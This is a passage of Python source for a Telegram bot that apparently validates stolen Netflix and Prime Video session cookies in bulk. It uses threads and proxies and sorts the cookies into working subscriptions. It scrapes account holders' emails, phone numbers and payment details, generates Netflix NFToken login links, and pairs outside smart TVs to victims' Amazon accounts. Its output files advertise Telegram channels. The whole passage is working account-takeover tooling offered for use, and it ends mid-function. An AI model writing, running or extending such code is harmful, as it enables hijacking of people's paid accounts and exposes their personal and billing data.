                rendered = f"Profiles ({info['profileCount']})"
            if use_emojis:
                rendered = decorate_notification_label(rendered, True)
            lines.append(f"{rendered}: {values[key]}")
    return lines


def get_nftoken_mode(config):
    raw = config.get("nftoken", False)
    if isinstance(raw, bool):
        return "both" if raw else "false"
    m = str(raw).strip().lower()
    if m in {"false", "off", "none", "0"}:
        return "false"
    if m in {"pc", "desktop"}:
        return "pc"
    if m in {"mobile", "phone"}:
        return "mobile"
    return "both"


def get_add_emojis_mode(config):
    raw = (config or {}).get("add_emojis", "webhook")
    if isinstance(raw, bool):
        return "both" if raw else "false"
    m = str(raw).strip().lower()
    if m in {"false", "off", "none", "0", "no"}:
        return "false"
    if m in {"txt", "file"}:
        return "txt"
    return "both" if m in {"both", "all", "true", "on", "1"} else "webhook"


def should_add_emojis(config, target):
    mode = get_add_emojis_mode(config)
    t = str(target or "").lower()
    return mode in {"txt", "both"} if t == "txt" else mode in {"webhook", "both"}


def build_nftoken_links(token, mode="both"):
    t = decode_netflix_value(token)
    if not t or str(mode).lower() == "false":
        return []
    if str(mode).lower() == "pc":
        return [("🖥️ PC Login", f"https://netflix.com/?nftoken={t}")]
    if str(mode).lower() == "mobile":
        return [("📱 Phone Login", f"https://netflix.com/unsupported?nftoken={t}")]
    return [("📱 Phone Login", f"https://netflix.com/unsupported?nftoken={t}"),
            ("🖥️ PC Login", f"https://netflix.com/login?nftoken={t}"),
            ("📺 TV Login", f"https://netflix.com/tv8?nftoken={t}")]


def get_nftoken_expiry_utc(expires=None):
    n = decode_netflix_value(expires)
    if isinstance(n, str) and n.strip().isdigit():
        n = int(n.strip())
    if isinstance(n, (int, float)):
        try:
            ts = int(n)
            if len(str(abs(ts))) == 13:
                ts //= 1000
            return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        except Exception:
            pass
    return (datetime.utcnow() + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")


def get_nftoken_expiry_unix(expires_at_utc):
    c = decode_netflix_value(expires_at_utc)
    if not c:
        return None
    try:
        return int(datetime.strptime(c, "%Y-%m-%d %H:%M:%S UTC")
                   .replace(tzinfo=timezone.utc).timestamp())
    except Exception:
        return None


def has_usable_nftoken(data):
    if not isinstance(data, dict):
        return False
    t = decode_netflix_value(data.get("token"))
    return bool(t) and str(t).lower() not in {"unavailable", "unknown", "none", "null", "false"}


def create_nftoken(cookie_dict, attempts=1):
    nid = decode_netflix_value(cookie_dict.get("NetflixId"))
    if not nid:
        return None, "missing NetflixId"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={nid}"
    last = "NFToken API error"
    for _ in range(max(1, attempts)):
        try:
            r = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS,
                             headers=headers, timeout=30, verify=False)
            if r.status_code != 200:
                last = str(r.status_code)
                continue
            data = r.json()
            td = (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {}
            token = decode_netflix_value(td.get("token"))
            if token:
                return {"token": token, "expires_at_utc": get_nftoken_expiry_utc(td.get("expires"))}, None
            last = "token missing"
        except Exception as exc:
            last = str(exc)[:60]
    return None, last


def format_cookie_file(info, cookie_content, config, is_subscribed, nftoken_data=None):
    mode = get_nftoken_mode(config)
    emojis = should_add_emojis(config, "txt")
    div = "-" * 98
    lines = [f"Telegram:\n. https://t.me/Bouliizz\nhttps://t.me/boulizcloudd\n"
             f"{'HIT' if is_subscribed else 'FREE'} 👇 :", ""]
    lines.extend(build_account_detail_lines(config, info, is_subscribed, emojis))
    if is_subscribed and mode != "false" and has_usable_nftoken(nftoken_data):
        lines += ["", div, "", "NFToken DETAILS :👇", "", f"NFToken: {nftoken_data['token']}"]
        for label, link in build_nftoken_links(nftoken_data.get("token"), mode):
            lines.append(f"{label}: {link}")
        if nftoken_data.get("expires_at_utc"):
            lines.append(f"{decorate_notification_label('Valid Till (UTC)', emojis)}: "
                         f"{nftoken_data['expires_at_utc']}")
    lines += ["", div, "", "Checker", "Netflix COOKIE :👇", "", cookie_content.strip(), ""]
    return "\n".join(lines)


def extract_info_from_graphql_payload(text):
    try:
        payload = json.loads(text)
    except Exception:
        return {}
    data = (payload or {}).get("data") if isinstance(payload, dict) else None
    if not isinstance(data, dict):
        return {}
    ga = data.get("growthAccount") or {}
    cp = data.get("currentProfile") or {}
    cur_plan = ((ga.get("currentPlan") or {}).get("plan") or {})
    nxt_plan = ((ga.get("nextPlan") or {}).get("plan") or {})
    nbd = ga.get("nextBillingDate") or {}
    hold = ga.get("growthHoldMetadata") or {}
    raw_phone = ((ga.get("growthLocalizablePhoneNumber") or {}).get("rawPhoneNumber")) or {}
    pm = (ga.get("growthPaymentMethods") or [])
    pm0 = pm[0] if pm and isinstance(pm[0], dict) else {}
    info = {
        "accountOwnerName": decode_netflix_value(cp.get("name")),
        "countryOfSignup": decode_netflix_value(((ga.get("countryOfSignUp") or {}).get("code"))),
        "memberSince": decode_netflix_value(ga.get("memberSince")),
        "nextBillingDate": decode_netflix_value(nbd.get("localDate") or nbd.get("date")),
        "membershipStatus": decode_netflix_value(ga.get("membershipStatus")),
        "localizedPlanName": decode_netflix_value(cur_plan.get("name") or nxt_plan.get("name")),
        "videoQuality": decode_netflix_value(cur_plan.get("videoQuality")),
        "holdStatus": format_boolean_label(hold.get("isUserOnHold") if isinstance(hold, dict) else None),
        "phoneNumber": normalize_phone_number(
            ((raw_phone.get("phoneNumberDigits") or {}).get("value")
             if isinstance(raw_phone, dict) else raw_phone),
            raw_phone.get("countryCode") if isinstance(raw_phone, dict) else None),
        "paymentMethodType": decode_netflix_value((pm0.get("paymentOptionLogo") or {}).get("paymentOptionLogo")),
    }
    email_obj = ((cp.get("growthEmail") or {}).get("email") or {})
    if isinstance(email_obj, dict) and email_obj.get("value"):
        info["email"] = decode_netflix_value(email_obj["value"])
    return {k: v for k, v in info.items() if v not in (None, "", [], {})}


def extract_info(text):
    gql = extract_info_from_graphql_payload(text)
    if has_complete_account_info(gql):
        out = dict(gql)
    else:
        out = {
            "email": extract_first_match(text, [r'"emailAddress"\s*:\s*"([^"]+)"',
                                                r'"email"\s*:\s*"([^"]+)"']),
            "countryOfSignup": extract_first_match(text, [r'"currentCountry"\s*:\s*"([^"]+)"',
                                                          r'"countryOfSignup":\s*"([^"]+)"']),
            "memberSince": extract_first_match(text, [r'"memberSince":\s*"([^"]+)"']),
            "nextBillingDate": extract_first_match(text, [r'"nextBillingDate"\s*:\s*"([^"]+)"']),
            "membershipStatus": extract_first_match(text, [r'"membershipStatus":\s*"([^"]+)"']),
            "maxStreams": extract_first_match(text, [r'"maxStreams"\s*:\s*"?([^",}]+)"?']),
            "localizedPlanName": extract_first_match(text, [
                r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"']),
            "videoQuality": extract_first_match(text, [r'"videoQuality"\s*:\s*"([^"]+)"']),
            "holdStatus": extract_bool_value(text, [r'"holdStatus"\s*:\s*(true|false)',
                                                    r'"isUserOnHold"\s*:\s*(true|false)']),
            "accountOwnerName": extract_first_match(text, [r'"firstName"\s*:\s*"([^"]+)"']),
            "profiles": extract_profile_names(text),
        }
        out = merge_info(gql, out)
    out.setdefault("countryOfSignup", None)
    out.setdefault("membershipStatus", None)
    out.setdefault("localizedPlanName", None)
    if out.get("holdStatus") is None and out.get("membershipStatus"):
        st = normalize_plan_key(out["membershipStatus"])
        if st == "current_member":
            out["holdStatus"] = "No"
        elif any(t in st for t in ("hold", "past_due", "paused", "suspend")):
            out["holdStatus"] = "Yes"
    out["phoneDisplay"] = normalize_phone_number(out.get("phoneNumber"), out.get("countryOfSignup"))
    if out.get("profiles"):
        out["profileCount"] = len([n for n in out["profiles"].split(", ") if n])
        out["profilesDisplay"] = out["profiles"]
    return out


def get_account_page(session, proxy=None, request_timeout=15, fallback_account_page=False):
    headers = {"User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                              "AppleWebKit/537.36 (KHTML, like Gecko) "
                              "Chrome/124.0.0.0 Safari/537.36"),
               "Accept-Encoding": "identity"}
    r = session.get("https://www.netflix.com/account/membership",
                    headers=headers, proxies=proxy, timeout=request_timeout)
    if r.status_code == 200 and r.text:
        primary = extract_info(r.text)
        if not fallback_account_page or has_complete_account_info(primary):
            return r.text, r.status_code, primary
        fb = None
        try:
            r2 = session.get("https://www.netflix.com/YourAccount",
                             headers=headers, proxies=proxy, timeout=request_timeout)
            if r2.status_code == 200 and r2.text:
                fb = extract_info(r2.text)
        except Exception:
            fb = None
        return r.text, r.status_code, merge_info(primary, fb)
    return r.text, r.status_code, None


def describe_http_error(code):
    return {403: "HTTP 403 Forbidden", 429: "HTTP 429 Rate Limited",
            500: "HTTP 500 Server Error", 502: "HTTP 502 Bad Gateway",
            503: "HTTP 503 Service Unavailable", 504: "HTTP 504 Gateway Timeout"
            }.get(code, f"HTTP {code}")


# ======================================================================
# ENVIRONMENT
# ======================================================================
START_TS = time.time()
ACTIVE_JOBS = 0
_jobs_lock = threading.Lock()

BOT_TOKEN = (os.environ.get("BOT_TOKEN") or "").strip()
ADMIN_CHAT_IDS = {c.strip() for c in (os.environ.get("ADMIN_CHAT_IDS")
                                      or os.environ.get("ALLOWED_CHAT_IDS") or "")
                  .replace(";", ",").split(",") if c.strip()}
DATA_DIR = (os.environ.get("DATA_DIR") or "/var/data").strip() or "/var/data"
PORT = int(os.environ.get("PORT") or 8080)


def env_int(name, default, floor=1):
    try:
        return max(int(os.environ.get(name, "") or default), floor)
    except ValueError:
        return default


MAX_UPLOAD_MB = env_int("MAX_UPLOAD_MB", 50)
MAX_UPLOAD_BYTES = MAX_UPLOAD_MB * 1024 * 1024
THREADS = env_int("THREADS", 30)
MAX_THREADS = env_int("MAX_THREADS", 200)
ANIM_INTERVAL = float(os.environ.get("ANIM_INTERVAL") or 0.9)
SEEN_TTL_DAYS = env_int("SEEN_TTL_DAYS", 3)
NFTOKEN_TTL_HOURS = env_int("NFTOKEN_TTL_HOURS", 20)

ALLOWED_EXTS = {".txt", ".zip", ".rar"}
SEEN_FILES = {"nf": "seen_nf.txt", "pv": "seen_pv.txt"}
SERVICE_LABEL = {"nf": "Netflix", "pv": "Prime Video"}
SERVICE_ICON = {"nf": "🔴", "pv": "🔵"}
PLAN_ORDER = ["premium", "standard", "standard_with_ads", "basic", "mobile"]
PLAN_LABEL = {"premium": "Premium", "standard": "Standard",
              "standard_with_ads": "Standard with Ads", "basic": "Basic",
              "mobile": "Mobile", "extra_member_premium": "Premium (Extra)",
              "prime": "Prime"}

_print_lock = threading.Lock()


def log(msg):
    with _print_lock:
        print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}", flush=True)


def esc(value):
    return html.escape(str(value if value is not None else "-"), quote=False)


def mask(value, keep=3):
    v = (value or "").strip()
    if not v:
        return "-"
    if "@" in v:
        u, _, d = v.partition("@")
        return (u[:keep] + "***@" + d) if u else v
    return v[:keep] + "***" + v[-2:] if len(v) > keep + 2 else v


def new_job_id():
    return datetime.now().strftime("%Y%m%d_%H%M%S") + "_" + secrets.token_hex(3)


def fingerprint(svc, cookies):
    key = cookies.get("NetflixId") if svc == "nf" else (
        cookies.get("at-main") or cookies.get("session-token"))
    return hashlib.sha1(str(key or json.dumps(cookies, sort_keys=True))
                        .encode("utf-8", "ignore")).hexdigest()


# ----------------------------------------------------------------------
# Paths
# ----------------------------------------------------------------------
try:
    os.makedirs(DATA_DIR, exist_ok=True)
    os.chdir(DATA_DIR)
    create_base_folders()
    ACC_DIR = "accounts"
    JOBS_DIR = "jobs"
    for _d in (ACC_DIR, JOBS_DIR):
        os.makedirs(_d, exist_ok=True)
    DATA_OK = True
except Exception as _e:
    print(f"[FATAL] data dir unusable: {_e}")
    ACC_DIR, JOBS_DIR, DATA_OK = "accounts", "jobs", False

RUNTIME_CONFIG, _CFG_SRC = load_config()
RUNTIME_CONFIG["display"]["mode"] = "log"
PROXIES = load_proxies()

TELEGRAM_API = "https://api.telegram.org/bot" + BOT_TOKEN if BOT_TOKEN else ""

# Telegram transport: own session, no keep-alive reuse across polls
_tg_session = requests.Session()
_tg_session.trust_env = False
_tg_lock = threading.Lock()


# ======================================================================
# HEALTH SERVER (keeps Render web deploys alive)
# ======================================================================
def start_health_server():
    class Handler(BaseHTTPRequestHandler):
        def _send(self, payload, code=200):
            body = json.dumps(payload).encode()
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            try:
                self.wfile.write(body)
            except Exception:
                pass

        def do_GET(self):
            self._send({"ok": True, "service": "cookie-checker-bot",
                        "uptime_s": int(time.time() - START_TS),
                        "threads": THREADS, "proxies": len(PROXIES),
                        "active_jobs": ACTIVE_JOBS, "data_ok": DATA_OK})

        def do_HEAD(self):
            self._send({})

        def log_message(self, *args):
            pass

    try:
        srv = ThreadingHTTPServer(("0.0.0.0", PORT), Handler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        log(f"health server on 0.0.0.0:{PORT}")
    except Exception as exc:
        log(f"health server failed: {exc}")


# ======================================================================
# TELEGRAM API (crash proof)
# ======================================================================
def api(method, files=None, **params):
    if not TELEGRAM_API:
        return None
    url = f"{TELEGRAM_API}/{method}"
    delay = 1.0
    for attempt in range(4):
        try:
            headers = {"Connection": "close"}
            with _tg_lock:
                if files:
                    r = _tg_session.post(url, data=params, files=files,
                                         headers=headers, timeout=(10, 120))
                else:
                    r = _tg_session.post(url, json=params, headers=headers,
                                         timeout=(10, 60))
            data = r.json()
            if data.get("ok"):
                return data.get("result")
            code = data.get("error_code")
            if code == 429:
                time.sleep(int((data.get("parameters") or {}).get("retry_after", 2)))
                continue
            if code and 400 <= code < 500:
                return None
            delay = min(delay * 2, 8)
        except Exception as exc:
            log(f"api {method} fail ({attempt + 1}/4): {type(exc).__name__}")
            time.sleep(delay)
            delay = min(delay * 2, 8)
    return None


def send_message(chat_id, text, keyboard=None, preview=False):
    params = {"chat_id": chat_id, "text": text, "parse_mode": "HTML",
              "disable_web_page_preview": not preview}
    if keyboard:
        params["reply_markup"] = {"inline_keyboard": keyboard}
    return api("sendMessage", **params)


def edit_message(chat_id, message_id, text, keyboard=None):
    params = {"chat_id": chat_id, "message_id": message_id, "text": text,
              "parse_mode": "HTML", "disable_web_page_preview": True}
    if keyboard:
        params["reply_markup"] = {"inline_keyboard": keyboard}
    return api("editMessageText", **params)


def answer_cb(cb_id, text=""):
    return api("answerCallbackQuery", callback_query_id=cb_id, text=text[:190])


def send_document(chat_id, path, caption=""):
    try:
        with open(path, "rb") as fh:
            return api("sendDocument",
                       files={"document": (os.path.basename(path), fh, "application/zip")},
                       chat_id=chat_id, caption=caption[:900], parse_mode="HTML")
    except Exception as exc:
        log(f"send_document failed: {exc}")
        return None


def download_file(file_id, dest):
    last = None
    for attempt in range(3):
        try:
            res = api("getFile", file_id=file_id) or {}
            fpath = res.get("file_path")
            if not fpath:
                raise RuntimeError("getFile returned no path")
            url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fpath}"
            with requests.get(url, stream=True, timeout=(10, 180),
                              headers={"Connection": "close"}) as r:
                r.raise_for_status()
                with open(dest, "wb") as fh:
                    for chunk in r.iter_content(65536):
                        if chunk:
                            fh.write(chunk)
            if os.path.getsize(dest) > 0:
                return dest
            raise RuntimeError("empty download")
        except Exception as exc:
            last = exc
            try:
                if os.path.exists(dest):
                    os.remove(dest)
            except Exception:
                pass
            time.sleep(1.5 * (attempt + 1))
    raise last or RuntimeError("download failed")


# ======================================================================
# ANIMATION
# ======================================================================
SPIN = ["◐", "◓", "◑", "◒"]
PULSE = ["▁", "▂", "▃", "▄", "▅", "▆", "▇", "█", "▇", "▆", "▅", "▄", "▃", "▂"]


class LiveStatus:
    def __init__(self, chat_id, svc, total):
        self.chat_id, self.svc, self.total = chat_id, svc, total
        self.done = self.hits = self.free = self.bad = self.errors = 0
        self.started = time.time()
        self.message_id = None
        self.lock = threading.Lock()
        self.stop = threading.Event()
        self.thread = None

    def bump(self, key):
        with self.lock:
            setattr(self, key, getattr(self, key) + 1)
            self.done += 1

    def render(self, finished=False):
        with self.lock:
            elapsed = max(time.time() - self.started, 0.001)
            cpm = int(self.done / elapsed * 60)
            pct = 100 if self.total == 0 else int(self.done / self.total * 100)
            filled = int(14 * pct / 100)
            bar = "█" * filled + "░" * (14 - filled)
            spin = "✔" if finished else SPIN[int(elapsed * 4) % len(SPIN)]
            pulse = "█" if finished else PULSE[int(elapsed * 6) % len(PULSE)]
            head = "🏁 <b>Finished</b>" if finished else f"{spin} <b>Checking…</b>"
            text = (f"{head}\n{SERVICE_ICON[self.svc]} <b>{SERVICE_LABEL[self.svc]}</b>\n"
                    f"<code>{bar}</code> {pct}%\n\n"
                    f"✅ Hits <b>{self.hits}</b>   ⬜ Free <b>{self.free}</b>\n"
                    f"⛔ Dead <b>{self.bad}</b>   ⚠️ Errors <b>{self.errors}</b>\n\n"
                    f"⚡ {pulse} {cpm} CPM\n📦 {self.done} / {self.total}")
            label = (f"✔ Done {self.done}/{self.total}" if finished
                     else f"{spin} Working {self.done}/{self.total} {pulse}")
            kb = [[{"text": label, "callback_data": "nop"},
                   {"text": f"📊 {cpm} CPM", "callback_data": "nop"}]]
            return text, kb

    def start(self):
        text, kb = self.render()
        for _ in range(3):
            res = send_message(self.chat_id, text, kb)
            if res:
                self.message_id = res.get("message_id")
                break
            time.sleep(1.2)
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def _loop(self):
        while not self.stop.wait(ANIM_INTERVAL):
            if self.message_id:
                text, kb = self.render()
                edit_message(self.chat_id, self.message_id, text, kb)

    def finish(self):
        self.stop.set()
        if self.thread:
            self.thread.join(timeout=3)
        if self.message_id:
            text, kb = self.render(finished=True)
            edit_message(self.chat_id, self.message_id, text, kb)


# ======================================================================
# UNPACKING
# ======================================================================
def have_tool(name):
    return shutil.which(name) is not None


RAR_TOOLS = [t for t in ("bsdtar", "7z", "unrar") if have_tool(t)]


def run_tool(cmd, cwd):
    try:
        return subprocess.run(cmd, cwd=cwd, capture_output=True, timeout=300).returncode == 0
    except Exception:
        return False


def extract_rar(path, dest):
    os.makedirs(dest, exist_ok=True)
    base = os.path.dirname(path)
    for tool in RAR_TOOLS:
        cmd = (["bsdtar", "-xf", path, "-C", dest] if tool == "bsdtar"
               else ["7z", "x", "-y", "-o" + dest, path] if tool == "7z"
               else ["unrar", "x", "-o+", "-y", path, dest + "/"])
        if run_tool(cmd, base):
            return True
    try:
        import rarfile
        with rarfile.RarFile(path) as rf:
            rf.extractall(dest)
        return True
    except Exception:
        return False


def unpack_archive(src, dest):
    os.makedirs(dest, exist_ok=True)
    ext = os.path.splitext(src)[1].lower()
    if ext == ".zip":
        try:
            with zipfile.ZipFile(src) as zf:
                if zf.testzip():
                    raise zipfile.BadZipFile("corrupt member")
                zf.extractall(dest)
        except Exception as exc:
            log(f"zip extract failed: {exc}")
            if not extract_rar(src, dest):
                raise ValueError("invalid zip")
    elif ext == ".rar":
        if not extract_rar(src, dest):
            raise ValueError("invalid rar (no extractor available)")
    else:
        return [src]
    found = []
    for root, _dirs, names in os.walk(dest):
        for name in names:
            if name.lower().endswith((".txt", ".json")):
                found.append(os.path.join(root, name))
    return found


# ======================================================================
# SEEN STORE / VAULT
# ======================================================================
def load_seen(svc):
    path = SEEN_FILES[svc]
    out = {}
    if not os.path.exists(path):
        return out
    cutoff = time.time() - SEEN_TTL_DAYS * 86400
    changed = False
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                if "\t" in line:
                    ts_s, fp = line.split("\t", 1)
                    try:
                        ts = float(ts_s)
                    except ValueError:
                        continue
                else:
                    ts, fp, changed = time.time(), line, True
                if ts >= cutoff:
                    out[fp] = ts
                else:
                    changed = True
    except Exception:
        pass
    if changed:
        rewrite_seen(svc, out)
    return out


def rewrite_seen(svc, mapping):
    tmp = SEEN_FILES[svc] + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fh:
        for fp, ts in mapping.items():
            fh.write("%.0f\t%s\n" % (ts, fp))
    os.replace(tmp, SEEN_FILES[svc])


def add_seen(svc, fps):
    if not fps:
        return
    m = load_seen(svc)
    now = time.time()
    for fp in fps:
        m[fp] = now
    rewrite_seen(svc, m)


def reset_seen(svc=None):
    removed = 0
    for s in ([svc] if svc else list(SEEN_FILES)):
        if os.path.exists(SEEN_FILES[s]):
            try:
                os.remove(SEEN_FILES[s])
                removed += 1
            except Exception:
                pass
    return removed


def vault_path(chat_id, svc):
    return os.path.join(ACC_DIR, f"{chat_id}_{svc}.json")


def load_vault(chat_id, svc):
    p = vault_path(chat_id, svc)
    if not os.path.exists(p):
        return []
    try:
        with open(p, "r", encoding="utf-8") as fh:
            d = json.load(fh)
        return d if isinstance(d, list) else []
    except Exception:
        return []


def save_vault(chat_id, svc, items):
    tmp = vault_path(chat_id, svc) + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fh:
        json.dump(items, fh, indent=2, ensure_ascii=False)
    os.replace(tmp, vault_path(chat_id, svc))


def vault_fps(chat_id, svc):
    return {i.get("fp") for i in load_vault(chat_id, svc) if i.get("fp")}


def store_account(chat_id, svc, record):
    items = load_vault(chat_id, svc)
    items.append(record)
    save_vault(chat_id, svc, items)


def update_account(chat_id, svc, idx, patch):
    items = load_vault(chat_id, svc)
    if 0 <= idx < len(items):
        items[idx].update(patch)
        save_vault(chat_id, svc, items)
        return items[idx]
    return None


def token_valid(item):
    return bool(item.get("nftoken")) and int(item.get("nftoken_exp") or 0) > time.time() + 120


def ensure_nftoken(chat_id, svc, idx):
    items = load_vault(chat_id, svc)
    if idx >= len(items):
        return None, "account not found"
    if token_valid(items[idx]):
        return items[idx]["nftoken"], None
    data, err = create_nftoken(cookies_dict_from_netscape(items[idx].get("payload", "")), 3)
    if not data:
        return None, err or "token generation failed"
    exp = get_nftoken_expiry_unix(data["expires_at_utc"]) or int(
        time.time() + NFTOKEN_TTL_HOURS * 3600)
    update_account(chat_id, svc, idx, {"nftoken": data["token"], "nftoken_exp": exp})
    return data["token"], None


# ======================================================================
# PRIME
# ======================================================================
PV_KEYS = ("at-main", "session-token", "x-main", "at-main-av", "ubid-main")
AMZ_CBL_URL = "https://www.amazon.com/a/code"
AMZ_ACCOUNT_URL = "https://www.amazon.com/gp/video/settings"
PV_HDRS = {"User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                          "Chrome/128.0.0.0 Safari/537.36"),
           "Accept-Language": "en-US,en;q=0.9",
           "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}
PV_TIMEOUT = (8, 14)


def pv_cookies_from_text(text):
    cookies = {}
    for line in text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            if any(k.lower() == parts[5].strip().lower() for k in PV_KEYS):
                cookies[parts[5].strip()] = parts[6].strip()
            continue
        for chunk in line.split(";"):
            chunk = chunk.strip()
            if "=" not in chunk:
                continue
            name, _, value = chunk.partition("=")
            name, value = name.strip(), value.strip().strip('"')
            if any(k.lower() == name.lower() for k in PV_KEYS):
                cookies[name] = value
    return cookies


def pv_cookies_to_text(cookies):
    return "; ".join(f"{k}={v}" for k, v in cookies.items())


def check_prime_cookie(cookies):
    if not any(k in cookies for k in ("at-main", "at-main-av", "session-token")):
        return {"status": "bad", "reason": "missing auth cookies", "info": {}}
    header = pv_cookies_to_text(cookies)
    try:
        r = requests.get(AMZ_CBL_URL, headers={**PV_HDRS, "Cookie": header},
                         allow_redirects=False, timeout=PV_TIMEOUT, verify=False)
    except Exception as exc:
        return {"status": "error", "reason": type(exc).__name__, "info": {}}
    if r.status_code in (301, 302) and "signin" in (r.headers.get("Location") or ""):
        return {"status": "bad", "reason": "logged out", "info": {}}
    if r.status_code != 200:
        return {"status": "error", "reason": f"http {r.status_code}", "info": {}}
    lc = cookies.get("lc-main-av") or cookies.get("lc-main") or "en_US"
    info = {"country": lc.split("_")[-1].upper() if "_" in lc else "US",
            "account_name": None, "is_subscribed": False}
    try:
        a = requests.get(AMZ_ACCOUNT_URL, headers={**PV_HDRS, "Cookie": header},
                         allow_redirects=True, timeout=PV_TIMEOUT, verify=False)
        body = a.text or ""
    except Exception as exc:
        return {"status": "error", "reason": type(exc).__name__, "info": info}
    low = body.lower()
    if '"isprime":true' in low or '"isprime": true' in low or "prime membership" in low:
        info["is_subscribed"] = True
    m = re.search(r'"name"\s*:\s*"([^"]{2,60})"', body)
    if m:
        info["account_name"] = m.group(1).strip()
    if not info["is_subscribed"]:
        return {"status": "free", "reason": "no prime subscription", "info": info}
    return {"status": "hit", "info": info, "plan_key": "prime", "plan_label": "Prime"}


def pair_smart_tv(cookies, tv_code):
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper()
    if len(code) != 6:
        return {"success": False, "error": "TV code must be 6 characters"}
    headers = {**PV_HDRS, "Cookie": pv_cookies_to_text(cookies)}
    try:
        r = requests.get(AMZ_CBL_URL, headers=headers, allow_redirects=False,
                         timeout=PV_TIMEOUT, verify=False)
    except Exception as exc:
        return {"success": False, "error": f"CBL unreachable: {exc}"}
    if r.status_code in (301, 302) and "signin" in (r.headers.get("Location") or ""):
        return {"success": False, "error": "cookie logged out"}
    m = re.search(r'name="csrf"\s+value="([^"]+)"', r.text or "")
    csrf = m.group(1) if m else ""
    try:
        r2 = requests.post(AMZ_CBL_URL,
                           headers={**headers, "Content-Type": "application/x-www-form-urlencoded",
                                    "anti-csrftoken-a2z": csrf},
                           data={"code": code, "csrf": csrf, "appAction": "REGISTER_DEVICE"},
                           allow_redirects=True, timeout=PV_TIMEOUT, verify=False)
    except Exception as exc:
        return {"success": False, "error": f"pair failed: {exc}"}
    low = (r2.text or "").lower()
    if r2.status_code == 200 and ("success" in low or "registered" in low or "all set" in low):
        return {"success": True}
    return {"success": False, "error": f"no confirmation (http {r2.status_code})"}


# ======================================================================
# NETFLIX CHECK
# ======================================================================
def check_netflix_bundle(cookies, netscape_text):
    session = requests.Session()
    session.trust_env = False
    session.cookies.update(cookies)
    try:
        text, status, info = get_account_page(session, None, 15, True)
    except Exception as exc:
        return {"status": "error", "reason": type(exc).__name__, "info": {}}
    if status != 200 or not text:
        if status in (301, 302, 303):
            return {"status": "bad", "reason": "logged out", "info": {}}
        return {"status": "error", "reason": describe_http_error(status), "info": {}}
    info = info or extract_info(text)
    if not info.get("countryOfSignup") or info.get("countryOfSignup") == "null":
        return {"status": "bad", "reason": "incomplete account page", "info": info}
    if not is_subscribed_account(info):
        return {"status": "free", "reason": "no subscription", "info": info}
    if is_on_hold_account(info):
        return {"status": "free", "reason": "on hold", "info": info}
    key, _folder, label = derive_output_plan_bucket(info, True)
    nft, _err = create_nftoken(cookies, 2)
    return {"status": "hit", "info": info, "plan_key": key, "plan_label": label, "nftoken": nft}


# ======================================================================
# JOB RUNNER
# ======================================================================
def run_job(chat_id, svc, tasks, job_dir):
    global ACTIVE_JOBS
    with _jobs_lock:
        ACTIVE_JOBS += 1
    try:
        if not tasks:
            send_message(chat_id, "⚠️ Job started with 0 cookies.")
            return
        out_dir = os.path.join(job_dir, "out")
        os.makedirs(out_dir, exist_ok=True)
        status = LiveStatus(chat_id, svc, len(tasks))
        status.start()

        lock = threading.Lock()
        queue_ = list(tasks)
        queue_.reverse()
        reasons = []

        def worker():
            while True:
                with lock:
                    if not queue_:
                        return
                    task = queue_.pop()
                try:
                    if svc == "nf":
                        result = check_netflix_bundle(task["cookies"], task["netscape"])
                    else:
                        result = check_prime_cookie(task["cookies"])
                except Exception as exc:
                    result = {"status": "error", "reason": type(exc).__name__, "info": {}}

                state = result.get("status")
                info = result.get("info") or {}
                if state == "hit":
                    fp = fingerprint(svc, task["cookies"])
                    if svc == "nf":
                        key = result.get("plan_key") or "unknown"
                        label = result.get("plan_label") or PLAN_LABEL.get(key, key)
                        nft = result.get("nftoken") or {}
                        payload = format_cookie_file(info, task["netscape"],
                                                     RUNTIME_CONFIG, True, nft)
                    else:
                        key, label, nft = "prime", "Prime", {}
                        payload = (f"Plan: Prime\nCountry: {info.get('country', 'XX')}\n"
                                   f"Account: {info.get('account_name') or '-'}\n\n"
                                   f"{task['raw'].strip()}\n")
                    record = {"fp": fp, "plan": key, "plan_label": label,
                              "email": info.get("email") or info.get("account_name") or "",
                              "country": (info.get("countryOfSignup") or info.get("country") or "XX").upper(),
                              "payload": task["netscape"] if svc == "nf" else task["raw"],
                              "nftoken": nft.get("token") or "",
                              "nftoken_exp": get_nftoken_expiry_unix(nft.get("expires_at_utc")) or 0,
                              "added": datetime.now().strftime("%Y-%m-%d %H:%M")}
                    with lock:
                        store_account(chat_id, svc, record)
                        write_text_file_safely(
                            os.path.join(out_dir, f"{key}_{record['country']}_{fp[:8]}.txt"),
                            payload)
                    status.bump("hits")
                elif state == "free":
                    status.bump("free")
                elif state == "error":
                    status.bump("errors")
                    if len(reasons) < 5:
                        reasons.append(result.get("reason", "error"))
                else:
                    status.bump("bad")
                    if len(reasons) < 5:
                        reasons.append(result.get("reason", "dead"))

        pool = max(1, min(THREADS, MAX_THREADS, len(tasks)))
        log(f"job start chat={chat_id} svc={svc} cookies={len(tasks)} threads={pool}")
        threads = [threading.Thread(target=worker, daemon=True) for _ in range(pool)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        status.finish()
        log(f"job done chat={chat_id} hits={status.hits} free={status.free} "
            f"bad={status.bad} err={status.errors}")

        if status.hits == 0:
            text = (f"😕 <b>No membership accounts found.</b>\n"
